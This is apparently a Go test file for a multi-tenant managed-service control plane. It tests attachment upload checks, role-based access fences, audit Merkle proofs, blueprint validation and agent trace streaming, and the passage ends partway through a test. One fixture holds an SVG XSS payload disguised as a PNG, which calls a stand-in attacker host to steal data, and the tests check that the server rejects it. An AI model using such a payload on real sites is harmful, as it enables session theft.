package server

import (
	"bytes"
	"context"
	"crypto/sha256"
	"encoding/hex"
	"errors"
	"io"
	"net/http"
	"net/http/httptest"
	"strings"
	"testing"
	"time"

	"connectrpc.com/connect"
	v1 "github.com/martinthommesen/openmsp/gen/go/openmsp/v1"
	"github.com/martinthommesen/openmsp/gen/go/openmsp/v1/openmspv1connect"
	"github.com/martinthommesen/openmsp/internal/audit"
	"github.com/martinthommesen/openmsp/internal/authz"
	"github.com/martinthommesen/openmsp/internal/id"
	"github.com/martinthommesen/openmsp/internal/storage"
	"github.com/martinthommesen/openmsp/internal/store/postgres"
)

func mintTestBearerHeader(t *testing.T, st *State, actorID, role, boundTenant string) http.Header {
	t.Helper()
	tok, err := st.TokenAuth.MintDevToken(actorID, role, boundTenant, time.Hour, time.Now().UTC())
	if err != nil {
		t.Fatalf("MintDevToken: %v", err)
	}
	h := http.Header{}
	h.Set("Authorization", "Bearer "+tok)
	return h
}

type testHeaderInterceptor struct {
	hdr http.Header
}

func (i testHeaderInterceptor) WrapUnary(next connect.UnaryFunc) connect.UnaryFunc {
	return func(ctx context.Context, req connect.AnyRequest) (connect.AnyResponse, error) {
		for k, vals := range i.hdr {
			for _, v := range vals {
				req.Header().Set(k, v)
			}
		}
		return next(ctx, req)
	}
}

func (i testHeaderInterceptor) WrapStreamingClient(next connect.StreamingClientFunc) connect.StreamingClientFunc {
	return func(ctx context.Context, spec connect.Spec) connect.StreamingClientConn {
		conn := next(ctx, spec)
		for k, vals := range i.hdr {
			for _, v := range vals {
				conn.RequestHeader().Set(k, v)
			}
		}
		return conn
	}
}

func (i testHeaderInterceptor) WrapStreamingHandler(next connect.StreamingHandlerFunc) connect.StreamingHandlerFunc {
	return next
}

func TestMilestone4VerifiedAttachmentsXSSBlockOrphanReaperAndWORMMerkleProofs(t *testing.T) {
	ctx, cancel := context.WithTimeout(context.Background(), 30*time.Second)
	defer cancel()

	st, err := NewState(ctx)
	if err != nil {
		t.Fatalf("NewState: %v", err)
	}
	defer st.Close(ctx)

	cp := NewControlPlaneServer(st)
	httpSrv := httptest.NewServer(cp.Handler())
	defer httpSrv.Close()
	if st.MemObjectStore != nil {
		st.MemObjectStore.SetPublicBaseURL(httpSrv.URL + "/dev-s3")
	}

	astridHdr := mintTestBearerHeader(t, st, id.DemoActorAstridID, "msp_lead", "")
	withHdr := func(h http.Header) connect.ClientOption {
		return connect.WithInterceptors(testHeaderInterceptor{hdr: h})
	}

	opsClient := openmspv1connect.NewOperationsServiceClient(httpSrv.Client(), httpSrv.URL, withHdr(astridHdr))
	auditClient := openmspv1connect.NewAuditServiceClient(httpSrv.Client(), httpSrv.URL, withHdr(astridHdr))
	catClient := openmspv1connect.NewCatalogServiceClient(httpSrv.Client(), httpSrv.URL, withHdr(astridHdr))
	intelClient := openmspv1connect.NewIntelligenceServiceClient(httpSrv.Client(), httpSrv.URL, withHdr(astridHdr))

	// 1. Valid 2-Phase Verified PDF Attachment Upload -> Confirm -> Forced-Attachment Download
	pdfData := []byte("%PDF-1.7\n1 0 obj\n<< /Type /Catalog /OpenMSP true >>\nendobj\n")
	pdfSum := sha256.Sum256(pdfData)
	pdfHex := hex.EncodeToString(pdfSum[:])

	upRes, err := opsClient.CreateAttachmentUploadUrl(ctx, connect.NewRequest(&v1.CreateAttachmentUploadUrlRequest{
		TenantId:     id.DemoTenantFjordBankID,
		WorkItemId:   id.DemoWorkItemFjordBank1042ID,
		Visibility:   v1.VisibilityTier_VISIBILITY_TIER_PUBLIC_REQUESTER,
		Filename:     "postmortem-fb-1042.pdf",
		ContentType:  "application/pdf",
		ByteSize:     int64(len(pdfData)),
		Sha256Digest: pdfHex,
	}))
	if err != nil {
		t.Fatalf("CreateAttachmentUploadUrl: %v", err)
	}

	// Download before ConfirmAttachmentUpload MUST fail closed!
	if _, err := opsClient.CreateAttachmentDownloadUrl(ctx, connect.NewRequest(&v1.CreateAttachmentDownloadUrlRequest{
		TenantId:     id.DemoTenantFjordBankID,
		AttachmentId: upRes.Msg.AttachmentId,
	})); err == nil {
		t.Fatal("expected unconfirmed attachment download URL request to fail closed")
	}

	putReq, _ := http.NewRequestWithContext(ctx, http.MethodPut, upRes.Msg.PresignedPutUrl, bytes.NewReader(pdfData))
	putReq.Header.Set("Content-Type", "application/pdf")
	putReq.Header.Set("X-Amz-Content-Sha256", pdfHex)
	putResp, err := httpSrv.Client().Do(putReq)
	if err != nil || putResp.StatusCode != http.StatusOK {
		t.Fatalf("presigned PUT failed: err=%v resp=%v", err, putResp)
	}
	_ = putResp.Body.Close()

	confRes, err := opsClient.ConfirmAttachmentUpload(ctx, connect.NewRequest(&v1.ConfirmAttachmentUploadRequest{
		TenantId:     id.DemoTenantFjordBankID,
		AttachmentId: upRes.Msg.AttachmentId,
	}))
	if err != nil {
		t.Fatalf("ConfirmAttachmentUpload: %v", err)
	}
	if confRes.Msg.Attachment.UploadStatus != "CLEAN_VERIFIED" || confRes.Msg.Attachment.ContentType != "application/pdf" {
		t.Fatalf("unexpected confirmed attachment: %+v", confRes.Msg.Attachment)
	}

	dlRes, err := opsClient.CreateAttachmentDownloadUrl(ctx, connect.NewRequest(&v1.CreateAttachmentDownloadUrlRequest{
		TenantId:     id.DemoTenantFjordBankID,
		AttachmentId: upRes.Msg.AttachmentId,
	}))
	if err != nil {
		t.Fatalf("CreateAttachmentDownloadUrl: %v", err)
	}
	getResp, err := httpSrv.Client().Get(dlRes.Msg.PresignedGetUrl)
	if err != nil || getResp.StatusCode != http.StatusOK {
		t.Fatalf("presigned GET failed: err=%v resp=%v", err, getResp)
	}
	gotBody, _ := io.ReadAll(getResp.Body)
	_ = getResp.Body.Close()
	if !bytes.Equal(gotBody, pdfData) || !strings.HasPrefix(getResp.Header.Get("Content-Disposition"), "attachment;") {
		t.Fatalf("unexpected downloaded bytes or Content-Disposition=%q", getResp.Header.Get("Content-Disposition"))
	}

	// 2. Disguised SVG XSS uploaded as image/png MUST be rejected and deleted from ObjectStore!
	xssPayload := []byte(`<svg onload="fetch('https://evil.example/steal')"></svg>`)
	xssSum := sha256.Sum256(xssPayload)
	xssHex := hex.EncodeToString(xssSum[:])
	xssUp, err := opsClient.CreateAttachmentUploadUrl(ctx, connect.NewRequest(&v1.CreateAttachmentUploadUrlRequest{
		TenantId:     id.DemoTenantFjordBankID,
		WorkItemId:   id.DemoWorkItemFjordBank1042ID,
		Visibility:   v1.VisibilityTier_VISIBILITY_TIER_PUBLIC_REQUESTER,
		Filename:     "screenshot.png",
		ContentType:  "image/png",
		ByteSize:     int64(len(xssPayload)),
		Sha256Digest: xssHex,
	}))
	if err != nil {
		t.Fatalf("CreateAttachmentUploadUrl(xss): %v", err)
	}
	xssPutReq, _ := http.NewRequestWithContext(ctx, http.MethodPut, xssUp.Msg.PresignedPutUrl, bytes.NewReader(xssPayload))
	xssPutReq.Header.Set("Content-Type", "image/png")
	xssPutReq.Header.Set("X-Amz-Content-Sha256", xssHex)
	xssPutResp, _ := httpSrv.Client().Do(xssPutReq)
	if xssPutResp != nil {
		_ = xssPutResp.Body.Close()
	}
	if _, err := opsClient.ConfirmAttachmentUpload(ctx, connect.NewRequest(&v1.ConfirmAttachmentUploadRequest{
		TenantId:     id.DemoTenantFjordBankID,
		AttachmentId: xssUp.Msg.AttachmentId,
	})); err == nil {
		t.Fatal("expected disguised SVG XSS attachment to fail ConfirmAttachmentUpload")
	}

	// 3. 30-Minute Orphan Reaper purges unconfirmed pending_upload rows & S3 objects
	orphanBody := []byte("unconfirmed diagnostic bundle\n")
	orphanSum := sha256.Sum256(orphanBody)
	orphanUp, err := opsClient.CreateAttachmentUploadUrl(ctx, connect.NewRequest(&v1.CreateAttachmentUploadUrlRequest{
		TenantId:     id.DemoTenantFjordBankID,
		WorkItemId:   id.DemoWorkItemFjordBank1042ID,
		Visibility:   v1.VisibilityTier_VISIBILITY_TIER_MSP_INTERNAL,
		Filename:     "abandoned.log",
		ContentType:  "text/plain",
		ByteSize:     int64(len(orphanBody)),
		Sha256Digest: hex.EncodeToString(orphanSum[:]),
	}))
	if err != nil {
		t.Fatalf("CreateAttachmentUploadUrl(orphan): %v", err)
	}
	reaped, err := st.ReapExpiredPendingAttachmentsAt(ctx, time.Now().UTC().Add(35*time.Minute), 30*time.Minute)
	if err != nil || reaped != 1 {
		t.Fatalf("expected 1 expired pending attachment reaped, got reaped=%d err=%v", reaped, err)
	}
	if _, err := opsClient.ConfirmAttachmentUpload(ctx, connect.NewRequest(&v1.ConfirmAttachmentUploadRequest{
		TenantId:     id.DemoTenantFjordBankID,
		AttachmentId: orphanUp.Msg.AttachmentId,
	})); err == nil {
		t.Fatal("expected reaped orphan attachment to be NotFound")
	}

	// 4. Seal WORM RFC-6962 Merkle Anchor over newly appended audit entries & verify inclusion proofs!
	sealRes, err := auditClient.SealMerkleAnchor(ctx, connect.NewRequest(&v1.SealMerkleAnchorRequest{
		TenantId: id.DemoTenantFjordBankID,
	}))
	if err != nil || sealRes.Msg.NoUnanchoredEntries || sealRes.Msg.Anchor == nil {
		t.Fatalf("SealMerkleAnchor failed: err=%v res=%+v", err, sealRes)
	}
	verifyRes, err := auditClient.VerifyAuditChain(ctx, connect.NewRequest(&v1.VerifyAuditChainRequest{
		TenantId: id.DemoTenantFjordBankID,
	}))
	if err != nil {
		t.Fatalf("VerifyAuditChain: %v", err)
	}
	if !verifyRes.Msg.ChainIntact || !verifyRes.Msg.OpenbaoHmacsVerified || !verifyRes.Msg.WormAnchorsVerified || verifyRes.Msg.VerifiedAnchorCount < 2 {
		t.Fatalf("expected intact chain + verified WORM Merkle anchors, got %+v", verifyRes.Msg)
	}
	proofRes, err := auditClient.GetMerkleProof(ctx, connect.NewRequest(&v1.GetMerkleProofRequest{
		TenantId:  id.DemoTenantFjordBankID,
		TenantSeq: sealRes.Msg.Anchor.ToSeq,
	}))
	if err != nil || !proofRes.Msg.ProofVerified || !proofRes.Msg.WormObjectVerified {
		t.Fatalf("GetMerkleProof failed: err=%v res=%+v", err, proofRes)
	}

	// 5. Server-Side Blueprint JSON-Schema + Layer-2 Override + CEL Priority Enforcement
	_, err = catClient.ApplyTenantBlueprintOverride(ctx, connect.NewRequest(&v1.ApplyTenantBlueprintOverrideRequest{
		TenantId:               id.DemoTenantOsloLogisticsID,
		BlueprintKey:           "k8s.namespace.provision",
		CompatibleMajorVersion: 1,
		SchemaSubtypePatchJson: `{"type":"object","required":["data_residency"],"properties":{"data_residency":{"type":"string","enum":["no-oslo","eu-north"]}}}`,
		CelGuardExtensions: &v1.BlueprintCelRules{
			PriorityCalcExpr: `fields["environment"] == "production" ? 1 : 4`,
		},
		Enabled: true,
	}))
	if err != nil {
		t.Fatalf("ApplyTenantBlueprintOverride: %v", err)
	}

	// Missing Layer-2 required field `data_residency` MUST fail CreateWorkItem!
	if _, err := opsClient.CreateWorkItem(ctx, connect.NewRequest(&v1.CreateWorkItemRequest{
		TenantId:         id.DemoTenantOsloLogisticsID,
		Kind:             v1.WorkItemKind_WORK_ITEM_KIND_SERVICE_ORDER,
		Title:            "Invalid Oslo Namespace Order",
		BlueprintId:      id.DemoBlueprintK8sNamespaceID,
		CustomFieldsJson: `{"namespace_slug":"fleet-prod","environment":"production","cpu_quota_cores":8,"cost_center":"CC-9001"}`,
	})); err == nil {
		t.Fatal("expected CreateWorkItem missing Layer-2 required field data_residency to fail schema validation")
	}

	validOrder, err := opsClient.CreateWorkItem(ctx, connect.NewRequest(&v1.CreateWorkItemRequest{
		TenantId:         id.DemoTenantOsloLogisticsID,
		Kind:             v1.WorkItemKind_WORK_ITEM_KIND_SERVICE_ORDER,
		Title:            "Valid Oslo Production Namespace Order",
		BlueprintId:      id.DemoBlueprintK8sNamespaceID,
		CustomFieldsJson: `{"namespace_slug":"fleet-prod","environment":"production","cpu_quota_cores":8,"cost_center":"CC-9001","data_residency":"no-oslo"}`,
	}))
	if err != nil {
		t.Fatalf("expected valid Layer-2 Blueprint payload to succeed, got %v", err)
	}
	if validOrder.Msg.WorkItem.Priority != 1 {
		t.Fatalf("expected Layer-2 CEL priority_calc_expr to compute Priority=1 for production, got %d", validOrder.Msg.WorkItem.Priority)
	}

	// 6. Live `StreamAgentTrace` tailing delivers dynamically appended frames until terminal phase!
	execRes, err := intelClient.CreateAgentExecution(ctx, connect.NewRequest(&v1.CreateAgentExecutionRequest{
		TenantId:           id.DemoTenantFjordBankID,
		WorkItemId:         id.DemoWorkItemFjordBank1042ID,
		TemporalWorkflowId: "wf-live-trace-test-1",
		TemporalRunId:      "run-live-1",
		LlmProviderModel:   "vllm/qwen2.5-coder-32b",
	}))
	if err != nil {
		t.Fatalf("CreateAgentExecution: %v", err)
	}
	execID := execRes.Msg.Execution.Id

	stream, err := intelClient.StreamAgentTrace(ctx, connect.NewRequest(&v1.StreamAgentTraceRequest{
		TenantId:         id.DemoTenantFjordBankID,
		AgentExecutionId: execID,
	}))
	if err != nil {
		t.Fatalf("StreamAgentTrace: %v", err)
	}

	go func() {
		time.Sleep(40 * time.Millisecond)
		_, _ = intelClient.AppendAgentTraceFrames(ctx, connect.NewRequest(&v1.AppendAgentTraceFramesRequest{
			TenantId:         id.DemoTenantFjordBankID,
			AgentExecutionId: execID,
			Frames: []*v1.AgentTraceFrame{
				{StepIndex: 1, Phase: v1.TracePhase_TRACE_PHASE_OBSERVE, Summary: "Live frame 1"},
			},
		}))
		time.Sleep(40 * time.Millisecond)
		_, _ = intelClient.AppendAgentTraceFrames(ctx, connect.NewRequest(&v1.AppendAgentTraceFramesRequest{
			TenantId:         id.DemoTenantFjordBankID,
			AgentExecutionId: execID,
			Frames: []*v1.AgentTraceFrame{
				{StepIndex: 2, Phase: v1.TracePhase_TRACE_PHASE_COMPLETE, Summary: "Live frame 2 complete"},
			},
		}))
	}()

	var received []string
	for stream.Receive() {
		received = append(received, stream.Msg().GetFrame().GetSummary())
	}
	if err := stream.Err(); err != nil {
		t.Fatalf("StreamAgentTrace stream error: %v", err)
	}
	if len(received) != 2 || received[0] != "Live frame 1" || received[1] != "Live frame 2 complete" {
		t.Fatalf("expected 2 live streamed frames, got %v", received)
	}
}

func TestMilestone4HardeningAuthZMerkleTailTraceBlueprintsAndCacheKeyLogout(t *testing.T) {
	ctx, cancel := context.WithTimeout(context.Background(), 30*time.Second)
	defer cancel()

	st, err := NewState(ctx)
	if err != nil {
		t.Fatalf("NewState: %v", err)
	}
	defer st.Close(ctx)

	// Grant a FjordBank client_it_staff relationship in SpiceDB for attachment & trace boundary tests
	clientITActorID := id.CanonicalOrV5("actor", "fjordbank-it-staff-1")
	if _, err := st.Authz.UpsertRelationships(ctx, []authz.Relationship{
		{
			ResourceType: authz.TypeTenantOrg,
			ResourceID:   id.DemoTenantFjordBankID,
			Relation:     "client_operator",
			SubjectType:  authz.TypeUser,
			SubjectID:    clientITActorID,
		},
	}); err != nil {
		t.Fatalf("UpsertRelationships(client_it_staff): %v", err)
	}

	cp := NewControlPlaneServer(st)
	httpSrv := httptest.NewServer(cp.Handler())
	defer httpSrv.Close()
	if st.MemObjectStore != nil {
		st.MemObjectStore.SetPublicBaseURL(httpSrv.URL + "/dev-s3")
	}

	withHdr := func(h http.Header) connect.ClientOption {
		return connect.WithInterceptors(testHeaderInterceptor{hdr: h})
	}
	astridHdr := mintTestBearerHeader(t, st, id.DemoActorAstridID, "msp_lead", "")
	clientITHdr := mintTestBearerHeader(t, st, clientITActorID, "client_it_staff", id.DemoTenantFjordBankID)
	henrikApproverHdr := mintTestBearerHeader(t, st, id.DemoActorHenrikID, "client_approver", id.DemoTenantFjordBankID)

	opsAstrid := openmspv1connect.NewOperationsServiceClient(httpSrv.Client(), httpSrv.URL, withHdr(astridHdr))
	opsClientIT := openmspv1connect.NewOperationsServiceClient(httpSrv.Client(), httpSrv.URL, withHdr(clientITHdr))
	opsHenrik := openmspv1connect.NewOperationsServiceClient(httpSrv.Client(), httpSrv.URL, withHdr(henrikApproverHdr))
	auditAstrid := openmspv1connect.NewAuditServiceClient(httpSrv.Client(), httpSrv.URL, withHdr(astridHdr))
	auditClientIT := openmspv1connect.NewAuditServiceClient(httpSrv.Client(), httpSrv.URL, withHdr(clientITHdr))
	catAstrid := openmspv1connect.NewCatalogServiceClient(httpSrv.Client(), httpSrv.URL, withHdr(astridHdr))
	intelAstrid := openmspv1connect.NewIntelligenceServiceClient(httpSrv.Client(), httpSrv.URL, withHdr(astridHdr))
	intelClientIT := openmspv1connect.NewIntelligenceServiceClient(httpSrv.Client(), httpSrv.URL, withHdr(clientITHdr))
	syncAstrid := openmspv1connect.NewSyncServiceClient(httpSrv.Client(), httpSrv.URL, withHdr(astridHdr))
	partyAstrid := openmspv1connect.NewPartyServiceClient(httpSrv.Client(), httpSrv.URL, withHdr(astridHdr))

	// 1. ConfirmAttachmentUpload uploader/MSP fence & client_it_staff DeleteAttachment visibility fence
	logBytes := []byte("2026-12-22T22:00:00Z INFO FjordBank diagnostic trace\n")
	logSum := sha256.Sum256(logBytes)
	logHex := hex.EncodeToString(logSum[:])
	upTenantVis, err := opsAstrid.CreateAttachmentUploadUrl(ctx, connect.NewRequest(&v1.CreateAttachmentUploadUrlRequest{
		TenantId:     id.DemoTenantFjordBankID,
		WorkItemId:   id.DemoWorkItemFjordBank1042ID,
		Visibility:   v1.VisibilityTier_VISIBILITY_TIER_TENANT_INTERNAL,
		Filename:     "fb-diag.log",
		ContentType:  "text/plain",
		ByteSize:     int64(len(logBytes)),
		Sha256Digest: logHex,
	}))
	if err != nil {
		t.Fatalf("CreateAttachmentUploadUrl: %v", err)
	}
	putReq, _ := http.NewRequestWithContext(ctx, http.MethodPut, upTenantVis.Msg.PresignedPutUrl, bytes.NewReader(logBytes))
	putReq.Header.Set("Content-Type", "text/plain")
	putReq.Header.Set("X-Amz-Content-Sha256", logHex)
	if resp, dErr := httpSrv.Client().Do(putReq); dErr != nil || resp.StatusCode != http.StatusOK {
		t.Fatalf("PUT failed: err=%v resp=%v", dErr, resp)
	} else {
		_ = resp.Body.Close()
	}

	// Non-uploader client_approver Henrik MUST NOT confirm Astrid's pending upload!
	if _, err := opsHenrik.ConfirmAttachmentUpload(ctx, connect.NewRequest(&v1.ConfirmAttachmentUploadRequest{
		TenantId:     id.DemoTenantFjordBankID,
		AttachmentId: upTenantVis.Msg.AttachmentId,
	})); connect.CodeOf(err) != connect.CodePermissionDenied {
		t.Fatalf("expected Henrik ConfirmAttachmentUpload on Astrid upload to fail PermissionDenied, got %v", err)
	}
	if _, err := opsAstrid.ConfirmAttachmentUpload(ctx, connect.NewRequest(&v1.ConfirmAttachmentUploadRequest{
		TenantId:     id.DemoTenantFjordBankID,
		AttachmentId: upTenantVis.Msg.AttachmentId,
	})); err != nil {
		t.Fatalf("Astrid ConfirmAttachmentUpload: %v", err)
	}
	// client_it_staff CAN delete a verified tenant_internal attachment
	if _, err := opsClientIT.DeleteAttachment(ctx, connect.NewRequest(&v1.DeleteAttachmentRequest{
		TenantId:     id.DemoTenantFjordBankID,
		AttachmentId: upTenantVis.Msg.AttachmentId,
	})); err != nil {
		t.Fatalf("expected client_it_staff DeleteAttachment on tenant_internal attachment to succeed, got %v", err)
	}

	// MSP-internal attachment MUST NOT be deletable by client_it_staff
	upMspVis, err := opsAstrid.CreateAttachmentUploadUrl(ctx, connect.NewRequest(&v1.CreateAttachmentUploadUrlRequest{
		TenantId:     id.DemoTenantFjordBankID,
		WorkItemId:   id.DemoWorkItemFjordBank1042ID,
		Visibility:   v1.VisibilityTier_VISIBILITY_TIER_MSP_INTERNAL,
		Filename:     "sre-internal.log",
		ContentType:  "text/plain",
		ByteSize:     int64(len(logBytes)),
		Sha256Digest: logHex,
	}))
	if err != nil {
		t.Fatalf("CreateAttachmentUploadUrl(msp_internal): %v", err)
	}
	putReq2, _ := http.NewRequestWithContext(ctx, http.MethodPut, upMspVis.Msg.PresignedPutUrl, bytes.NewReader(logBytes))
	putReq2.Header.Set("Content-Type", "text/plain")
	putReq2.Header.Set("X-Amz-Content-Sha256", logHex)
	if resp, dErr := httpSrv.Client().Do(putReq2); dErr == nil && resp != nil {
		_ = resp.Body.Close()
	}
	if _, err := opsAstrid.ConfirmAttachmentUpload(ctx, connect.NewRequest(&v1.ConfirmAttachmentUploadRequest{
		TenantId:     id.DemoTenantFjordBankID,
		AttachmentId: upMspVis.Msg.AttachmentId,
	})); err != nil {
		t.Fatalf("ConfirmAttachmentUpload(msp_internal): %v", err)
	}
	if _, err := opsClientIT.DeleteAttachment(ctx, connect.NewRequest(&v1.DeleteAttachmentRequest{
		TenantId:     id.DemoTenantFjordBankID,
		AttachmentId: upMspVis.Msg.AttachmentId,
	})); err == nil {
		t.Fatal("expected client_it_staff DeleteAttachment on msp_internal attachment to fail closed")
	}

	// 2. Agent Execution & Trace RPCs MUST block client_* principals (msp_internal telemetry!)
	execRes, err := intelAstrid.CreateAgentExecution(ctx, connect.NewRequest(&v1.CreateAgentExecutionRequest{
		TenantId:           id.DemoTenantFjordBankID,
		WorkItemId:         id.DemoWorkItemFjordBank1042ID,
		TemporalWorkflowId: "wf-trace-fence-1",
		TemporalRunId:      "run-fence-1",
		LlmProviderModel:   "vllm/qwen2.5-coder:32b",
	}))
	if err != nil {
		t.Fatalf("CreateAgentExecution: %v", err)
	}
	if _, err := intelClientIT.GetAgentExecution(ctx, connect.NewRequest(&v1.GetAgentExecutionRequest{
		TenantId:         id.DemoTenantFjordBankID,
		AgentExecutionId: execRes.Msg.Execution.Id,
	})); connect.CodeOf(err) != connect.CodePermissionDenied {
		t.Fatalf("expected client_it_staff GetAgentExecution to fail PermissionDenied, got %v", err)
	}
	if _, err := intelClientIT.ListAgentExecutions(ctx, connect.NewRequest(&v1.ListAgentExecutionsRequest{
		TenantId: id.DemoTenantFjordBankID,
	})); connect.CodeOf(err) != connect.CodePermissionDenied {
		t.Fatalf("expected client_it_staff ListAgentExecutions to fail PermissionDenied, got %v", err)
	}
	deniedStream, sErr := intelClientIT.StreamAgentTrace(ctx, connect.NewRequest(&v1.StreamAgentTraceRequest{
		TenantId:         id.DemoTenantFjordBankID,
		AgentExecutionId: execRes.Msg.Execution.Id,
	}))
	if sErr == nil {
		for deniedStream.Receive() {
		}
		sErr = deniedStream.Err()
	}
	if connect.CodeOf(sErr) != connect.CodePermissionDenied {
		t.Fatalf("expected client_it_staff StreamAgentTrace to fail PermissionDenied, got %v", sErr)
	}

	// 3. Manual SealMerkleAnchor restricted to MSP; idempotency_key dedupes; ListWORMObjects catches tail truncation!
	if _, err := auditClientIT.SealMerkleAnchor(ctx, connect.NewRequest(&v1.SealMerkleAnchorRequest{
		TenantId: id.DemoTenantFjordBankID,
	})); connect.CodeOf(err) != connect.CodePermissionDenied {
		t.Fatalf("expected client_it_staff SealMerkleAnchor to fail PermissionDenied, got %v", err)
	}
	seal1, err := auditAstrid.SealMerkleAnchor(ctx, connect.NewRequest(&v1.SealMerkleAnchorRequest{
		TenantId:       id.DemoTenantFjordBankID,
		IdempotencyKey: "idem-seal-m4-1",
	}))
	if err != nil || seal1.Msg.Anchor == nil {
		t.Fatalf("SealMerkleAnchor(1): err=%v msg=%+v", err, seal1)
	}
	seal2, err := auditAstrid.SealMerkleAnchor(ctx, connect.NewRequest(&v1.SealMerkleAnchorRequest{
		TenantId:       id.DemoTenantFjordBankID,
		IdempotencyKey: "idem-seal-m4-1",
	}))
	if err != nil || seal2.Msg.Anchor.GetId() != seal1.Msg.Anchor.GetId() {
		t.Fatalf("expected idempotent SealMerkleAnchor to return anchor %d, got err=%v msg=%+v", seal1.Msg.Anchor.GetId(), err, seal2)
	}
	// Simulate an unindexed WORM object left in S3 after a DB anchor row deletion -> VerifyAuditChain MUST flag WormAnchorsVerified=false!
	if _, err := st.ObjectStore.PutWORMObject(ctx, "tenants/"+id.DemoTenantFjordBankID+"/merkle/0000000000009000-0000000000009010.json", []byte(`{"rogue":true}`), "application/json", time.Now().UTC().Add(24*time.Hour)); err != nil {
		t.Fatalf("PutWORMObject(rogue): %v", err)
	}
	truncVerify, err := auditAstrid.VerifyAuditChain(ctx, connect.NewRequest(&v1.VerifyAuditChainRequest{
		TenantId: id.DemoTenantFjordBankID,
	}))
	if err != nil {
		t.Fatalf("VerifyAuditChain(truncation): %v", err)
	}
	if truncVerify.Msg.WormAnchorsVerified {
		t.Fatal("expected VerifyAuditChain to detect unindexed S3 WORM object (simulated DB anchor tail truncation)")
	}

	// 4. Blueprint Key -> UUID canonicalization, unknown Blueprint rejection, lowercase CEL guard, and UpdateWorkItem governance!
	if _, err := opsAstrid.CreateWorkItem(ctx, connect.NewRequest(&v1.CreateWorkItemRequest{
		TenantId:         id.DemoTenantFjordBankID,
		Kind:             v1.WorkItemKind_WORK_ITEM_KIND_TROUBLE_TICKET,
		Title:            "Unknown Blueprint Ticket",
		BlueprintId:      "unknown.blueprint.key",
		CustomFieldsJson: `{}`,
	})); connect.CodeOf(err) != connect.CodeNotFound {
		t.Fatalf("expected unknown BlueprintId to return CodeNotFound, got %v", err)
	}

	_, err = catAstrid.ApplyTenantBlueprintOverride(ctx, connect.NewRequest(&v1.ApplyTenantBlueprintOverrideRequest{
		TenantId:               id.DemoTenantFjordBankID,
		BlueprintKey:           "k8s.namespace.provision",
		CompatibleMajorVersion: 1,
		SchemaSubtypePatchJson: `{"properties":{"cpu_quota_cores":{"type":"integer","minimum":2,"maximum":16}}}`,
		CelGuardExtensions: &v1.BlueprintCelRules{
			TransitionGuardExpr: `to_state != "CLOSED" || fields["environment"] != "production"`,
		},
		Enabled: true,
	}))
	if err != nil {
		t.Fatalf("ApplyTenantBlueprintOverride: %v", err)
	}

	// Pass Blueprint KEY ("k8s.namespace.provision") instead of UUID -> must canonicalize to UUID & pin override!
	keyTicket, err := opsAstrid.CreateWorkItem(ctx, connect.NewRequest(&v1.CreateWorkItemRequest{
		TenantId:         id.DemoTenantFjordBankID,
		Kind:             v1.WorkItemKind_WORK_ITEM_KIND_TROUBLE_TICKET,
		Title:            "Ticket Created By Blueprint Key",
		BlueprintId:      "k8s.namespace.provision",
		CustomFieldsJson: `{"namespace_slug":"fb-checkout","environment":"production","cpu_quota_cores":8,"cost_center":"CC-100"}`,
	}))
	if err != nil {
		t.Fatalf("CreateWorkItem by Blueprint key: %v", err)
	}
	if keyTicket.Msg.WorkItem.BlueprintId != id.DemoBlueprintK8sNamespaceID || keyTicket.Msg.WorkItem.PinnedOverrideId == "" {
		t.Fatalf("expected Blueprint key canonicalized to UUID %s with pinned override, got bp=%q ov=%q", id.DemoBlueprintK8sNamespaceID, keyTicket.Msg.WorkItem.BlueprintId, keyTicket.Msg.WorkItem.PinnedOverrideId)
	}

	// Lowercase "closed" transition MUST be canonicalized to "CLOSED" BEFORE CEL guard evaluation (and therefore blocked!)
	_, _ = opsAstrid.TransitionWorkItem(ctx, connect.NewRequest(&v1.TransitionWorkItemRequest{
		TenantId:             id.DemoTenantFjordBankID,
		WorkItemId:           keyTicket.Msg.WorkItem.Id,
		ExpectedVersion:      keyTicket.Msg.WorkItem.Version,
		TargetLifecycleState: "IN_PROGRESS",
	}))
	_, _ = opsAstrid.TransitionWorkItem(ctx, connect.NewRequest(&v1.TransitionWorkItemRequest{
		TenantId:             id.DemoTenantFjordBankID,
		WorkItemId:           keyTicket.Msg.WorkItem.Id,
		ExpectedVersion:      keyTicket.Msg.WorkItem.Version + 1,
		TargetLifecycleState: "RESOLVED",
	}))
	if _, err := opsAstrid.TransitionWorkItem(ctx, connect.NewRequest(&v1.TransitionWorkItemRequest{
		TenantId:             id.DemoTenantFjordBankID,
		WorkItemId:           keyTicket.Msg.WorkItem.Id,
		ExpectedVersion:      keyTicket.Msg.WorkItem.Version + 2,
		TargetLifecycleState: "closed",
	})); connect.CodeOf(err) != connect.CodeFailedPrecondition {
		t.Fatalf("expected lowercase 'closed' transition to be canonicalized to 'CLOSED' and blocked by CEL transition_guard_expr, got %v", err)
	}

	// UpdateWorkItem.custom_fields_json validates against Blueprint on Tickets, and rejects mutations on SERVICE_ORDER!
	invalidCF := `{"namespace_slug":"fb-checkout","environment":"production","cpu_quota_cores":32,"cost_center":"CC-100"}`
	if _, err := opsAstrid.UpdateWorkItem(ctx, connect.NewRequest(&v1.UpdateWorkItemRequest{
		TenantId:         id.DemoTenantFjordBankID,
		WorkItemId:       keyTicket.Msg.WorkItem.Id,
		ExpectedVersion:  keyTicket.Msg.WorkItem.Version + 2,
		CustomFieldsJson: &invalidCF,
	})); connect.CodeOf(err) != connect.CodeInvalidArgument {
		t.Fatalf("expected UpdateWorkItem violating Layer-2 cpu_quota_cores<=16 to return CodeInvalidArgument, got %v", err)
	}

	svcOrder, err := opsAstrid.CreateWorkItem(ctx, connect.NewRequest(&v1.CreateWorkItemRequest{
		TenantId:         id.DemoTenantFjordBankID,
		Kind:             v1.WorkItemKind_WORK_ITEM_KIND_SERVICE_ORDER,
		Title:            "Immutable Dispatched Order",
		BlueprintId:      "k8s.namespace.provision",
		CustomFieldsJson: `{"namespace_slug":"fb-order","environment":"staging","cpu_quota_cores":4,"cost_center":"CC-101"}`,
	}))
	if err != nil {
		t.Fatalf("CreateWorkItem(SERVICE_ORDER): %v", err)
	}
	orderPatch := `{"namespace_slug":"fb-order-mutated","environment":"staging","cpu_quota_cores":4,"cost_center":"CC-101"}`
	if _, err := opsAstrid.UpdateWorkItem(ctx, connect.NewRequest(&v1.UpdateWorkItemRequest{
		TenantId:         id.DemoTenantFjordBankID,
		WorkItemId:       svcOrder.Msg.WorkItem.Id,
		ExpectedVersion:  svcOrder.Msg.WorkItem.Version,
		CustomFieldsJson: &orderPatch,
	})); connect.CodeOf(err) != connect.CodeFailedPrecondition {
